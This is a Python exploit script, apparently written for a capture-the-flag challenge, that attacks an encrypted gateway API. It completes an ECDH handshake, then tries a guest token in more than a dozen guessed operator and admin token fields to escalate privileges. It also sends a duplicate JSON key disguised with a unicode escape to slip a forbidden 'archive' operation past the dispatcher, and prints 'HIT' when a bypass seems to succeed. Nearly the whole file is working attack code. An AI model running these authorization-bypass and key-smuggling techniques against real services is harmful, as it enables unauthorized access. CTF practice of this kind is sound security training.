#!/usr/bin/env python3
"""Handshake with a valid guest token also placed in operator_token-like fields;
check status.channel and bypass dispatch of 'archive'."""
import sys, json, base64, os, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

def call(key, sid, pt, seq):
    iv = os.urandom(12)
    out = key.encrypt(iv, pt, gw.cj({"seq": seq, "sid": sid, "v": 1}))
    env = {"sid": sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, b = gw.http_post_json("/api/gateway", env)
    if st != 200: return st, b[:120]
    j = json.loads(b)
    if "error" in j: return st, json.dumps(j).encode()[:120]
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    return st, key.decrypt(base64.b64decode(j["iv"]), buf, gw.cj({"seq": j["seq"], "sid": sid, "v": 1}))

def main():
    FIELDS = ["operator_token", "op_token", "operatorToken", "access_token", "admin_token",
              "elevated_token", "operator", "operator_access", "operatorkey", "operator_key",
              "token", "auth_token", "access"]
    st, hd, b = gw.http_post_json("/api/session", {}); tok = json.loads(b)["guest_token"]
    time.sleep(0.8)
    for f in FIELDS:
        priv = ec.generate_private_key(ec.SECP256R1())
        pub = priv.public_key().public_bytes(serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)
        body = {"guest_token": tok, "client_pub": gw.b64e(pub), f: tok}
        st, hd, b = gw.http_post_json("/api/transport/handshake", body)
        if st != 200:
            print(f, "HS", st, b[:80], flush=True); time.sleep(0.8); continue
        j = json.loads(b)
        sp = ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), base64.b64decode(j["server_pub"]))
        shared = priv.exchange(ec.ECDH(), sp)
        key = AESGCM(HKDF(algorithm=hashes.SHA256(), length=32, salt=base64.b64decode(j["salt"]), info=gw.INFO).derive(shared))
        sid = j["sid"]
        s1, r1 = call(key, sid, b'{"op":"status","args":{}}', 1)
        ch = None
        try: ch = json.loads(r1).get("channel")
        except Exception: pass
        time.sleep(0.5)
        s2, r2 = call(key, sid, ('{"op":"status","\\u006fp":"archive","args":{}}').encode(), 2)
        print(f, "=> channel", ch, "archive", s2, r2[:60], flush=True)
        if ch != "ga" or not (s2 == 400 and b"bad envelope" in r2):
            print("HIT!!!", f, ch, s2, r2[:200], flush=True)
        time.sleep(0.8)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
